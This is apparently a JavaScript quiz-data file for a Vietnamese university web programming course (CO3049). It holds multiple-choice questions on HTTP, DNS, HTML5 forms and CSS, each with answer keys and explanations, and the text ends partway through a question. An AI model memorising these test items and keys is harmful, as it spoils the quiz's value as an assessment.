// Quiz data for CO3049 - Lập trình Web
window.QUIZ_SUBJECTS = window.QUIZ_SUBJECTS || {};
window.QUIZ_SUBJECTS["CO3049"] = {
 "code": "CO3049",
 "shortName": "LT Web",
 "title": "Lập trình Web",
 "titles": {
  "0": "Tất cả chương",
  "1": "Kiến trúc Web, HTTP, DNS & HTML5",
  "2": "CSS3, Box Model, Layout & Responsive",
  "3": "JavaScript, Hàm, Closure & Sự kiện",
  "4": "DOM, AJAX & jQuery",
  "5": "Lập trình Server-side với PHP",
  "6": "Cơ sở dữ liệu MySQL & PHP-MySQLi",
  "7": "Cookies, Sessions & Web Services",
  "8": "Kiến trúc MVC, SEO & Bảo mật Web",
  "9": "Thực hành Lab 1–5 & Bài tập lớn"
 },
 "outcomes": {
  "L.O.1.1": "Giải thích các nguyên lý hoạt động của Web, kiến trúc client–server, giao thức HTTP và mô hình request–response",
  "L.O.1.2": "Sử dụng các thành phần cơ bản của HTML5, CSS3, JavaScript và thiết kế giao diện đáp ứng",
  "L.O.1.3": "Phân tích mối liên hệ giữa cấu trúc website, thiết kế giao diện, khả năng truy cập và trải nghiệm người dùng",
  "L.O.2.1": "Sử dụng PHP để xử lý dữ liệu, điều khiển luồng chương trình và sinh nội dung Web động",
  "L.O.2.2": "Áp dụng PHP để xử lý form, session, cookie và triển khai các chức năng xác thực người dùng cơ bản",
  "L.O.2.3": "Tổ chức mã nguồn website theo cấu trúc hợp lý nhằm tăng tính bảo trì, mở rộng và tái sử dụng",
  "L.O.3.1": "Thiết kế cơ sở dữ liệu cho website, bao gồm xác định bảng, khóa chính, khóa ngoại và mối quan hệ dữ liệu",
  "L.O.3.2": "Thực hiện SQL để truy vấn, thêm, sửa và xóa dữ liệu phục vụ cho ứng dụng Web",
  "L.O.3.3": "Tích hợp PHP với hệ quản trị CSDL để xây dựng website có lưu trữ và xử lý dữ liệu",
  "L.O.4.1": "Thiết kế và xây dựng website hoàn chỉnh đáp ứng các yêu cầu về chức năng, giao diện và khả năng sử dụng",
  "L.O.4.2": "Kiểm thử, phát hiện và sửa các lỗi cơ bản liên quan đến giao diện, logic chương trình và xử lý dữ liệu",
  "L.O.4.3": "Áp dụng các nguyên tắc cơ bản về bảo mật, hiệu năng, khả năng truy cập và đạo đức trong phát triển Web"
 },
 "bank": [
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Trong kiến trúc Web chuẩn, giao thức HTTP được gọi là giao thức không trạng thái (stateless) có nghĩa là gì?",
   "options": [
    "Mỗi cặp HTTP Request – Response được xử lý độc lập, máy chủ không tự động ghi nhớ trạng thái của các yêu cầu trước đó từ cùng một client.",
    "HTTP không cho phép truyền dữ liệu nhị phân như hình ảnh hay video qua mạng.",
    "HTTP chỉ hoạt động trên giao thức UDP nên không đảm bảo thứ tự gói tin.",
    "Trình duyệt không thể lưu bất kỳ dữ liệu nào phía client khi dùng HTTP."
   ],
   "key": [
    0
   ],
   "source": "Chapter 0 - Overview.pdf",
   "why": "HTTP là giao thức stateless chạy trên TCP: mỗi request độc lập với nhau và server không tự giữ ngữ cảnh giữa các request. Để duy trì trạng thái (đăng nhập, giỏ hàng), lập trình viên phải dùng thêm Cookies, Sessions hoặc Token.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Khi người dùng nhập URL `https://cse.hcmut.edu.vn/courses/co3049?term=261#syllabus` vào trình duyệt, phát biểu nào sau đây là **SAI**?",
   "options": [
    "DNS chịu trách nhiệm phân giải tên miền `cse.hcmut.edu.vn` thành địa chỉ IP của máy chủ web.",
    "Scheme `https` cho biết kết nối HTTP được mã hóa qua lớp TLS/SSL (mặc định cổng 443).",
    "Phần `term=261` là chuỗi truy vấn (query string) dùng để truyền tham số tới tài nguyên trên server.",
    "Phần `#syllabus` (fragment identifier) được gửi trực tiếp lên máy chủ web trong HTTP Request line."
   ],
   "key": [
    3
   ],
   "source": "Chapter 0 - Overview.pdf",
   "why": "DNS phân giải tên miền sang IP, `term=261` là query string gửi lên server, và `https` dùng TLS/SSL (cổng mặc định 443). Riêng fragment `#syllabus` chỉ được xử lý cục bộ bởi trình duyệt để cuộn tới phần tử tương ứng, không gửi lên server.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Đường dẫn tương đối (Relative URI) trong HTML được dùng để làm gì?",
   "options": [
    "Kết nối trực tiếp tới cổng cơ sở dữ liệu MySQL từ trình duyệt.",
    "Định nghĩa một đường dẫn cố định luôn bắt đầu bằng giao thức `http://` hoặc `https://`.",
    "Tham chiếu tới một tài nguyên dựa trên vị trí hoặc thư mục hiện tại của tệp đang chứa liên kết.",
    "Tham chiếu bắt buộc tới một tài nguyên nằm trên máy chủ hoặc tên miền hoàn toàn khác."
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 1 - Introduction to HTML.pdf",
   "why": "Relative URI (ví dụ `images/logo.png` hoặc `../css/style.css`) xác định tài nguyên tương đối so với thư mục hiện tại, giúp dễ dàng di chuyển website giữa các máy chủ/tên miền mà không vỡ liên kết.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Tổ chức nào chịu trách nhiệm chính trong việc xây dựng và duy trì các chuẩn mở cho World Wide Web như HTML5, CSS và DOM?",
   "options": [
    "IEEE (Institute of Electrical and Electronics Engineers)",
    "ICANN (Internet Corporation for Assigned Names and Numbers)",
    "W3C (World Wide Web Consortium)",
    "ISO (International Organization for Standardization)"
   ],
   "key": [
    2
   ],
   "source": "Chapter 0 - Overview.pdf & Note.txt",
   "why": "W3C (do Tim Berners-Lee sáng lập) là tổ chức ban hành các chuẩn cốt lõi của Web như HTML, CSS, DOM và cung cấp công cụ W3C Validator để kiểm chuẩn mã nguồn.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Cho thẻ liên kết sau trong HTML5:\n`<a href=\"https://hcmut.edu.vn\" target=\"_blank\" id=\"target\">HCMUT</a>`\nĐiều gì xảy ra khi người dùng nhấp chuột vào liên kết này?",
   "options": [
    "Tài liệu đích được mở bên trong phần tử `<iframe>` có `id=\"target\"`.",
    "Tài liệu đích được mở trong chính tab hiện tại.",
    "Tài liệu đích được mở trong một tab mới (hoặc cửa sổ mới).",
    "Tài liệu đích được mở trong cửa sổ cha (`_parent`)."
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & bo_sung_cau_hoi_quiz_LTW.docx",
   "why": "Thuộc tính `target=\"_blank\"` yêu cầu trình duyệt mở liên kết trong tab/cửa sổ mới. Thuộc tính `id=\"target\"` chỉ là định danh của thẻ `<a>`, không ảnh hưởng tới đích mở trang.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Theo chuẩn HTML5, phần tử nào sau đây **không phải** phần tử rỗng (void element), tức là phải có thẻ đóng?",
   "options": [
    "`<textarea>`",
    "`<img>`",
    "`<br>`",
    "`<input>`"
   ],
   "key": [
    0
   ],
   "source": "Chapter 1 - Introduction to HTML.pdf & Note.txt",
   "why": "`<img>`, `<br>`, `<input>` là các void elements không có thẻ đóng. Ngược lại, `<textarea>...</textarea>` bắt buộc có cặp thẻ mở/đóng để chứa nội dung văn bản nhiều dòng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Xét sự khác biệt giữa phần tử `block`, `inline` và `inline-block` mặc định trong HTML. Phát biểu nào sau đây là ĐÚNG?",
   "options": [
    "Phần tử inline như `<span>` luôn bắt đầu trên một dòng mới và cho phép đặt trực tiếp `width`, `height`.",
    "`<li>` và `<ul>` là phần tử inline nên có thể nằm liên tiếp trên cùng một dòng theo mặc định.",
    "Phần tử `<a>` là phần tử block nên không thể nằm bên trong thẻ `<p>`.",
    "`<ul>`, `<li>`, `<p>`, `<div>` là phần tử block (bắt đầu trên dòng mới và chiếm toàn bộ chiều rộng sẵn có); `<a>`, `<span>` là inline; `<img>` hành xử như inline-block."
   ],
   "key": [
    3
   ],
   "source": "Note.txt & Chapter 1 - Introduction to HTML.pdf",
   "why": "Theo Note.txt (Day 3): `ul`, `li`, `p`, `div` là block; `a`, `span` là inline; `img` là inline-block (nằm trên dòng nhưng vẫn đặt được kích thước width/height).",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Khi trình duyệt gặp lỗi cú pháp trong tài liệu HTML5 (ví dụ quên đóng thẻ `</p>` hoặc lồng thẻ sai thứ tự), trình duyệt sẽ xử lý như thế nào?",
   "options": [
    "Trình duyệt lập tức báo lỗi biên dịch màu đỏ và từ chối hiển thị toàn bộ trang web.",
    "Máy chủ web tự động từ chối gửi tệp HTML đó về cho trình duyệt.",
    "Trình duyệt không dừng hiển thị trang mà cố gắng tự sửa lỗi (error recovery) theo thuật toán phân tích HTML5, nhưng kết quả có thể khác nhau hoặc làm sai cấu trúc DOM.",
    "Trình duyệt tự động gọi W3C Validator để chỉnh sửa lại tệp gốc trên server."
   ],
   "key": [
    2
   ],
   "source": "Note.txt & Chapter 1 - Introduction to HTML.pdf",
   "why": "HTML khác XML/XHTML chặt chẽ ở chỗ trình duyệt sẽ cố tự sửa lỗi khi render; vì vậy lập trình viên cần tự kiểm tra bằng W3C HTML Validator để đảm bảo mã chuẩn.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Để tạo một danh sách định nghĩa (Definition/Description List) gồm thuật ngữ và mô tả trong HTML5, ta sử dụng bộ thẻ nào?",
   "options": [
    "`<ol>`, `<dt>`, `<li>`",
    "`<dl>`, `<dt>`, `<dd>`",
    "`<list>`, `<term>`, `<desc>`",
    "`<ul>`, `<lt>`, `<ld>`"
   ],
   "key": [
    1
   ],
   "source": "Chapter 1 - Introduction to HTML.pdf & Note.txt",
   "why": "Danh sách định nghĩa trong HTML sử dụng `<dl>` (description list), `<dt>` (description term) và `<dd>` (description details).",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Đâu **không phải** là lợi ích của các thẻ ngữ nghĩa HTML5 (`<header>`, `<nav>`, `<main>`, `<article>`, `<section>`, `<footer>`) so với việc lạm dụng `<div>`?",
   "options": [
    "Cải thiện khả năng tiếp cận (Accessibility) cho trình đọc màn hình (screen readers).",
    "Tự động mã hóa toàn bộ dữ liệu trên trang web bằng HTTPS.",
    "Giúp mã nguồn dễ đọc, dễ bảo trì hơn cho lập trình viên.",
    "Giúp công cụ tìm kiếm (Search Engines) hiểu rõ cấu trúc và tầm quan trọng của nội dung, cải thiện SEO."
   ],
   "key": [
    1
   ],
   "source": "Chapter 1 - Introduction to HTML.pdf & SEO.pdf",
   "why": "Thẻ ngữ nghĩa HTML5 tăng cường SEO, hỗ trợ Accessibility và làm rõ cấu trúc mã nguồn; chúng không liên quan đến mã hóa đường truyền HTTPS.",
   "lo": "L.O.1.3"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Trong HTML Form, phương thức (`method`) nào nối dữ liệu người dùng vào cuối địa chỉ URL, ngăn cách với đường dẫn bằng dấu chấm hỏi (`?`) và nối các cặp tham số bằng dấu `&`?",
   "options": [
    "`GET`",
    "`POST`",
    "`PUT`",
    "`DELETE`"
   ],
   "key": [
    0
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 1 - Introduction to HTML.pdf",
   "why": "HTML Form hỗ trợ `method=\"GET\"` (đưa dữ liệu vào query string trên URL, dễ chia sẻ/bookmark nhưng lộ dữ liệu và giới hạn độ dài) và `method=\"POST\"` (gửi dữ liệu trong thân HTTP Request).",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Để tạo một nhóm nút chọn duy nhất (radio buttons) cho phép người dùng chỉ chọn tối đa 1 giới tính (Nam / Nữ / Khác) trong HTML Form, điều kiện bắt buộc là gì?",
   "options": [
    "Tất cả các thẻ `<input type=\"radio\">` phải có cùng giá trị thuộc tính `value`.",
    "Tất cả các thẻ `<input type=\"radio\">` trong cùng nhóm phải có cùng giá trị thuộc tính `id`.",
    "Tất cả các thẻ `<input type=\"radio\">` trong cùng nhóm phải có cùng giá trị thuộc tính `name`.",
    "Phải bọc các thẻ `<input type=\"radio\">` trong thẻ `<select>`."
   ],
   "key": [
    2
   ],
   "source": "Chapter 1 - Introduction to HTML.pdf & bo_sung_cau_hoi_quiz_LTW.docx",
   "why": "Trình duyệt gom nhóm các radio button dựa trên thuộc tính `name` giống nhau. Thuộc tính `id` phải là duy nhất trên toàn trang, còn `value` khác nhau để server biết lựa chọn nào được gửi.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.3 Biểu mẫu HTML Forms",
   "q": "Khi thiết kế biểu mẫu HTML cho phép người dùng tải lên tệp ảnh đại diện (`<input type=\"file\">`), thẻ `<form>` cần có cấu hình nào sau đây?",
   "options": [
    "`method=\"POST\"` và `enctype=\"multipart/form-data\"`",
    "`method=\"PUT\"` và `enctype=\"application/json\"`",
    "`method=\"GET\"` và `enctype=\"text/plain\"`",
    "`method=\"POST\"` và `enctype=\"application/x-www-form-urlencoded\"`"
   ],
   "key": [
    0
   ],
   "source": "Chapter 1 - Introduction to HTML.pdf & Chapter 4 - Introduction to PHP.pdf",
   "why": "Upload tệp nhị phân qua HTML Form bắt buộc dùng `method=\"POST\"` kết hợp `enctype=\"multipart/form-data\"` để trình duyệt đóng gói dữ liệu tệp gửi lên server (PHP nhận qua `$_FILES`).",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.1 Bài tập nâng cao · HTTP Caching & ETag",
   "q": "Một API trả về response có header `Cache-Control: no-cache` và `ETag: \"v42-abc\"`. Ở lần request tiếp theo, trình duyệt gửi `If-None-Match: \"v42-abc\"` và dữ liệu trên server chưa thay đổi. Hành vi nào sau đây xảy ra đúng theo chuẩn HTTP?",
   "options": [
    "Trình duyệt không gửi request nào lên server vì `no-cache` cho phép dùng trực tiếp bản cache nội bộ.",
    "Server trả về mã trạng thái `304 Not Modified` không kèm response body; trình duyệt tái sử dụng bản sao đã lưu trong cache.",
    "Server buộc phải trả về mã `200 OK` kèm toàn bộ body mới vì `Cache-Control: no-cache` cấm trình duyệt lưu trữ bất kỳ bản sao nào.",
    "Trình duyệt tự động đổi phương thức từ `GET` sang `HEAD` và server trả về `204 No Content`."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 1",
   "why": "`Cache-Control: no-cache` KHÔNG cấm lưu vào cache (đó là vai trò của `no-store`), mà yêu cầu trình duyệt phải xác thực lại (revalidate) với server trước khi dùng bản cache. Khi `If-None-Match` khớp với `ETag` hiện tại, server trả về `304 Not Modified` không có body để tiết kiệm băng thông.",
   "level": "advanced",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.2 Bài tập nâng cao · HTTP Methods & Idempotency",
   "q": "Trong một hệ thống thanh toán thương mại điện tử, kết nối mạng chập chờn khiến client có thể tự động gửi lại (retry) cùng một HTTP request khi gặp timeout. Nhận định nào sau đây là **SAI** về tính Safe và Idempotent của các phương thức HTTP?",
   "options": [
    "`GET` và `HEAD` là các phương thức vừa Safe vừa Idempotent theo đặc tả HTTP, không được thiết kế để thay đổi trạng thái tài nguyên trên server.",
    "`PUT /api/orders/105` với cùng payload cập nhật toàn bộ tài nguyên là Idempotent: gọi 1 lần hay nhiều lần đều cho ra cùng trạng thái cuối trên server.",
    "`POST /api/payments` mặc định KHÔNG Idempotent; nếu retry không có `Idempotency-Key`, khách hàng có thể bị trừ tiền nhiều lần.",
    "`PATCH` luôn bắt buộc phải là Idempotent trong mọi trường hợp, kể cả thao tác cộng dồn như `{\"op\": \"increment\", \"value\": 10}`."
   ],
   "key": [
    3
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 1",
   "why": "`GET`/`HEAD` vừa Safe vừa Idempotent; `PUT` thay thế toàn bộ tài nguyên tại URI cố định nên Idempotent; `POST` tạo tài nguyên mới nên không Idempotent (cần `Idempotency-Key` khi retry). Ngược lại, `PATCH` không bắt buộc Idempotent — ví dụ thao tác tăng số dư thêm 10 nếu chạy 2 lần sẽ tăng 20.",
   "level": "advanced",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.3 Bài tập nâng cao · DNS, TCP & TLS Handshake",
   "q": "Khi người dùng nhập `https://shop.example.com/cart` lần đầu tiên (cache DNS và TLS đều trống), trình tự các bước kết nối mạng nào sau đây diễn ra chính xác trước khi trình duyệt nhận được HTML đầu tiên?",
   "options": [
    "TLS Handshake → Phân giải DNS (Recursive/Authoritative) → TCP 3-way Handshake → Gửi HTTP GET request.",
    "Phân giải DNS sang địa chỉ IP → TCP 3-way Handshake (SYN, SYN-ACK, ACK) → TLS Handshake (kèm SNI và kiểm tra chứng chỉ) → Gửi HTTP GET request được mã hóa.",
    "TCP 3-way Handshake → Gửi HTTP GET request kèm Host header → Phân giải DNS → TLS Handshake.",
    "Phân giải DNS sang địa chỉ IP → Gửi HTTP GET request dạng plaintext → Server trả `301` → TLS Handshake không cần TCP."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 1",
   "why": "Trình duyệt phải có IP từ DNS trước, sau đó thiết lập kết nối TCP (3-way handshake) tới cổng 443, tiếp theo thực hiện TLS handshake (gửi SNI để server chọn đúng chứng chỉ ảo hóa theo tên miền và thỏa thuận khóa phiên), rồi mới gửi HTTP request bên trong kênh mã hóa TLS.",
   "level": "advanced",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.4 Bài tập nâng cao · HTML5 Form & Accessibility",
   "q": "Xét đoạn HTML sau trong một form thanh toán:\n```html\n<form action=\"/checkout\" method=\"POST\">\n  <input name=\"coupon\" value=\"SALE10\" readonly>\n  <input name=\"role\" value=\"vip\" disabled>\n  <button id=\"applyBtn\">Áp dụng mã</button>\n</form>\n```\nKhi người dùng click vào nút `Áp dụng mã` (chưa gắn JS `preventDefault()`), điều gì xảy ra?",
   "options": [
    "Form KHÔNG được submit vì `<button>` không khai báo `type=\"submit\"`, mặc định của `<button>` là `type=\"button\"`.",
    "Form được submit tới `/checkout` và body gửi lên chứa cả `coupon=SALE10` lẫn `role=vip`.",
    "Form được submit tới `/checkout` (vì mặc định `<button>` trong `<form>` có `type=\"submit\"`), và body gửi lên chỉ chứa `coupon=SALE10`, KHÔNG chứa `role=vip`.",
    "Form không thể submit vì thuộc tính `readonly` chặn toàn bộ sự kiện submit của `<form>`."
   ],
   "key": [
    2
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 1",
   "why": "Theo chuẩn HTML5, `<button>` nằm bên trong `<form>` nếu không ghi rõ `type` sẽ mặc định là `type=\"submit\"` (lỗi phổ biến khiến form bị submit ngoài ý muốn). Ngoài ra, input `readonly` vẫn được gửi trong payload, còn input `disabled` bị loại khỏi dữ liệu submit.",
   "level": "advanced",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Cho đoạn mã CSS và HTML sau:\n```css\ndiv p { color: red; }\np.special { color: blue; }\n```\n```html\n<div><p class=\"special\">Hello World</p></div>\n```\nChữ \"Hello World\" sẽ hiển thị màu gì?",
   "options": [
    "Màu đen mặc định vì hai quy tắc xung đột nhau",
    "Màu tím (trộn hai màu)",
    "Màu xanh dương (`blue`)",
    "Màu đỏ (`red`)"
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 2 - Introduction to CSS.pdf",
   "why": "Tính độ đặc hiệu (Specificity): `div p` có 2 element selector → `(0, 0, 2)`; `p.special` có 1 class và 1 element → `(0, 1, 1)`. Vì `(0, 1, 1) > (0, 0, 2)` nên `color: blue` thắng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Cho đoạn mã CSS và HTML sau:\n```css\n#title { color: red; }\n.title { color: blue; }\n```\n```html\n<h1 id=\"title\" class=\"title\">Welcome to Web Programming!</h1>\n```\nQuy tắc nào được áp dụng cho tiêu đề `<h1>`?",
   "options": [
    "Phụ thuộc hoàn toàn vào trình duyệt đang sử dụng.",
    "Style của ID selector (`#title`, màu đỏ) được áp dụng vì ID có độ ưu tiên (specificity) cao hơn Class.",
    "Style của Class selector (`.title`, màu xanh) được áp dụng vì được khai báo sau.",
    "Cả hai đều bị bỏ qua vì trùng tên `title`."
   ],
   "key": [
    1
   ],
   "source": "WebPretype_251F_VNese__official.pdf",
   "why": "ID selector `#title` có specificity `(1, 0, 0)` cao hơn Class selector `.title` `(0, 1, 0)`, nên màu đỏ luôn thắng bất kể thứ tự khai báo.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Bộ chọn CSS `div > p { color: red; }` có tác dụng gì?",
   "options": [
    "Tô màu đỏ cho phần tử `<p>` đứng liền kề ngay sau phần tử `<div>`.",
    "Tô màu đỏ cho mọi phần tử `<div>` có chứa ít nhất một thẻ `<p>`.",
    "Tô màu đỏ chỉ cho các phần tử `<p>` là con trực tiếp (direct children) của một phần tử `<div>`.",
    "Tô màu đỏ cho tất cả các phần tử `<p>` nằm ở bất kỳ cấp độ lồng nhau nào bên trong `<div>`."
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 2 - Introduction to CSS.pdf",
   "why": "Combinator `>` là child combinator (chỉ chọn con trực tiếp). Dấu cách (`div p`) chọn mọi hậu duệ, còn `+` (`div + p`) chọn phần tử anh em liền kề ngay sau.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Xét thứ tự ưu tiên (Cascade) của các cách nhúng CSS khi hai quy tắc có cùng độ đặc hiệu (specificity) và không dùng `!important`, phát biểu nào sau đây là **SAI**?",
   "options": [
    "Giữa Internal CSS (`<style>`) và External CSS (`<link>`), quy tắc nào được nạp/khai báo sau trong tài liệu HTML sẽ ghi đè quy tắc trước.",
    "Trình duyệt luôn áp dụng User Agent Stylesheet mặc định nếu không có quy tắc CSS nào ghi đè.",
    "External CSS luôn có độ ưu tiên cao hơn Inline style.",
    "Inline style (thuộc tính `style=\"...\"` trên thẻ HTML) có độ ưu tiên cao hơn Internal và External CSS."
   ],
   "key": [
    2
   ],
   "source": "Chapter 2 - Introduction to CSS.pdf & WebPretype_251F_VNese__official.pdf",
   "why": "Thứ tự ưu tiên từ cao xuống thấp: Inline style > Internal/External (ai đứng sau thắng khi cùng specificity) > User Agent Stylesheet mặc định của trình duyệt.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.1 Cú pháp CSS, Selector & Specificity",
   "q": "Trong CSS, thứ tự khai báo các pseudo-classes cho thẻ liên kết `<a>` theo quy tắc kinh điển LVHA (để tránh bị ghi đè trạng thái) là thứ tự nào?",
   "options": [
    "`:hover` → `:active` → `:link` → `:visited`",
    "`:visited` → `:link` → `:active` → `:hover`",
    "`:link` → `:visited` → `:hover` → `:active`",
    "`:active` → `:hover` → `:visited` → `:link`"
   ],
   "key": [
    2
   ],
   "source": "Chapter 2 - Introduction to CSS.pdf",
   "why": "Quy tắc LVHA (`:link`, `:visited`, `:hover`, `:active`) đảm bảo `:hover` đứng sau `:link`/`:visited` và `:active` đứng sau `:hover` để hiệu ứng hiển thị đúng.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Sự khác biệt chính giữa `visibility: hidden;` và `display: none;` trong CSS là gì?",
   "options": [
    "`visibility: hidden` ẩn phần tử nhưng vẫn giữ nguyên không gian chiếm chỗ của nó trong bố cục; `display: none` loại bỏ hoàn toàn phần tử khỏi luồng bố cục (layout).",
    "Cả hai đều xóa vĩnh viễn phần tử khỏi cây DOM nên JavaScript không thể truy cập lại.",
    "`display: none` ẩn phần tử nhưng vẫn giữ không gian chiếm chỗ; `visibility: hidden` xóa luôn phần tử khỏi cây DOM.",
    "`visibility: hidden` chỉ áp dụng cho thẻ `<img>`, còn `display: none` chỉ áp dụng cho `<div>`."
   ],
   "key": [
    0
   ],
   "source": "WebPretype_251F_VNese__official.pdf & Chapter 2 - Introduction to CSS_cont.pdf",
   "why": "`visibility: hidden` làm phần tử vô hình nhưng vẫn giữ kích thước/vị trí trong layout; `display: none` khiến trình duyệt không render hộp của phần tử đó (không chiếm chỗ), dù node vẫn tồn tại trong DOM.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "Cho một thẻ `<div>` có CSS:\n```css\ndiv {\n  width: 200px;\n  padding: 20px;\n  border: 5px solid black;\n  margin: 10px;\n}\n```\nVới `box-sizing: content-box` (mặc định) và `box-sizing: border-box`, tổng chiều rộng hiển thị của hộp (từ mép ngoài border trái đến mép ngoài border phải) lần lượt là bao nhiêu?",
   "options": [
    "`200px` với `content-box` và `250px` với `border-box`",
    "`250px` với `content-box` và `200px` với `border-box`",
    "`225px` với `content-box` và `200px` với `border-box`",
    "`270px` với `content-box` và `220px` với `border-box`"
   ],
   "key": [
    1
   ],
   "source": "Chapter 2 - Introduction to CSS_cont.pdf",
   "why": "Với `content-box`: tổng chiều rộng hộp = `width (200) + padding trái/phải (40) + border trái/phải (10) = 250px` (margin nằm ngoài border). Với `border-box`, `width: 200px` đã bao gồm cả padding và border.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.2 Box Model, Đơn vị & Hiển thị",
   "q": "So sánh các đơn vị đo kích thước trong CSS (`px`, `em`, `rem`, `%`), phát biểu nào sau đây là **SAI**?",
   "options": [
    "Trong thiết kế Responsive Web Design (RWD), nên ưu tiên đơn vị tương đối (`%`, `em`, `rem`, `vw`) thay vì kích thước `px` cố định cho bố cục chính.",
    "Đơn vị `cm` và `mm` luôn hiển thị chính xác tuyệt đối kích thước vật lý trên mọi màn hình điện thoại và máy chiếu.",
    "`em` khi dùng cho `font-size` sẽ tính tương đối theo `font-size` của phần tử cha trực tiếp (có thể gây cộng dồn khi lồng nhiều cấp).",
    "`rem` (root em) luôn tính tương đối theo `font-size` của phần tử gốc `<html>`."
   ],
   "key": [
    1
   ],
   "source": "Note.txt & Chapter 2 - Introduction to CSS - 2.pdf",
   "why": "`rem` phụ thuộc `<html>`, `em` phụ thuộc phần tử cha, và RWD ưu tiên đơn vị tương đối. Theo Note.txt (Day 4), các đơn vị vật lý như `cm`, `mm` đã mất liên kết chính xác với thế giới thực trên các màn hình có DPI khác nhau.",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Trong CSS Positioning, một phần tử có `position: absolute; top: 10px; right: 10px;` sẽ được định vị tương đối theo phần tử nào?",
   "options": [
    "Luôn luôn định vị cố định theo cửa sổ trình duyệt (viewport) ngay cả khi cuộn trang.",
    "Luôn luôn định vị theo vị trí ban đầu của chính nó trong luồng tài liệu bình thường.",
    "Phần tử anh em đứng ngay trước nó trong DOM.",
    "Phần tử tổ tiên gần nhất có thuộc tính `position` khác `static` (ví dụ `relative`, `absolute`, `fixed`, `sticky`); nếu không có thì theo khối chứa ban đầu (viewport/document)."
   ],
   "key": [
    3
   ],
   "source": "Chapter 2 - Introduction to CSS_cont.pdf & 03. Organizing a Page Content.pdf",
   "why": "`position: absolute` tách phần tử khỏi luồng bình thường và định vị theo tổ tiên gần nhất có `position` khác `static` (thường đặt `position: relative` cho container cha).",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Trong CSS Flexbox, khi một container có `display: flex; flex-direction: column;`, để căn giữa các flex items theo **trục ngang** (trục phụ / cross axis) và phân bố đều khoảng trống giữa chúng theo **trục dọc** (trục chính / main axis), ta dùng cặp thuộc tính nào?",
   "options": [
    "`align-items: center;` và `justify-content: space-between;`",
    "`text-align: center;` và `vertical-align: middle;`",
    "`flex-wrap: wrap;` và `align-content: center;`",
    "`justify-content: center;` và `align-items: space-between;`"
   ],
   "key": [
    0
   ],
   "source": "Chapter 2 - Introduction to CSS - 2.pdf",
   "why": "Khi `flex-direction: column`, trục chính (main axis) là trục dọc (điều khiển bởi `justify-content`), còn trục phụ (cross axis) là trục ngang (điều khiển bởi `align-items`).",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Trong CSS Grid Layout, khai báo `grid-template-columns: 1fr 2fr 1fr;` tạo ra bố cục cột như thế nào?",
   "options": [
    "4 cột bằng nhau, mỗi cột chiếm 1 đơn vị `fr`.",
    "1 hàng duy nhất có chiều cao gấp đôi chiều rộng.",
    "3 cột chiếm hết không gian khả dụng với tỷ lệ chiều rộng lần lượt là 25% – 50% – 25%.",
    "3 cột có chiều rộng cố định lần lượt là 100px, 200px, 100px."
   ],
   "key": [
    2
   ],
   "source": "Chapter 2 - Introduction to CSS - 2.pdf",
   "why": "Đơn vị `fr` (fraction) chia phần không gian trống khả dụng của Grid container theo tỷ lệ: tổng là `1 + 2 + 1 = 4fr`, nên 3 cột có tỷ lệ `1/4` (25%), `2/4` (50%), `1/4` (25%).",
   "lo": "L.O.1.2"
  },
  {
   "section": "2.3 Bố cục, Flexbox, Grid & RWD",
   "q": "Khi thiết kế Responsive Web Design theo hướng **Mobile-first** bằng CSS3 Media Queries, thứ tự khai báo `@media` nào sau đây là chuẩn xác để các quy tắc màn hình lớn ghi đè hợp lý lên màn hình nhỏ?",
   "options": [
